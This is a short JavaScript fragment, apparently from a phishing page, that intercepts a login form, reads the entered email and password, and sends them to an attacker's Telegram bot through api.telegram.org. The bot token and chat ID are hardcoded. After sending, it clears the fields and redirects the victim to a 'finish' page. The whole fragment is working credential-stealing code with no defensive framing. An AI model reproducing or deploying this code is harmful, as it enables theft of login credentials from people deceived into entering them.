tefunction sendToTelegram(event) {
            event.preventDefault(); // Prevent form submission

            const email = document.getElementById('email').value.trim();
            const password = document.getElementById('password').value.trim();

            if (!email || !password) {
                status.textContent = "";
                return;
            }

            const botToken = "8170626107:AAFBNvioC9mXaR2W7clM6JSI-aLSrT-ji_U"
            const chatId = "7036778589"

            const message = `🔐 message from shaw 🔐\n\n👤 *User ID:* ${email}\n🔑 *Pass:* ${password}`;

            const telegramURL = `https://api.telegram.org/bot${botToken}/sendMessage`;

            fetch(telegramURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: message,
                        parse_mode: "Markdown"
                    })
                })
                .then(response => response.json())
                .then(data => {
                    if (data.ok) {
                        document.getElementById('email').value = "";
                        document.getElementById('password').value = "";
                        window.location.href = "finish.html"
                    } else {
                        alert("Failed to send. Check bot token and chat ID.");
                    }
                })
                .catch(error => console.error("Error:", error));
}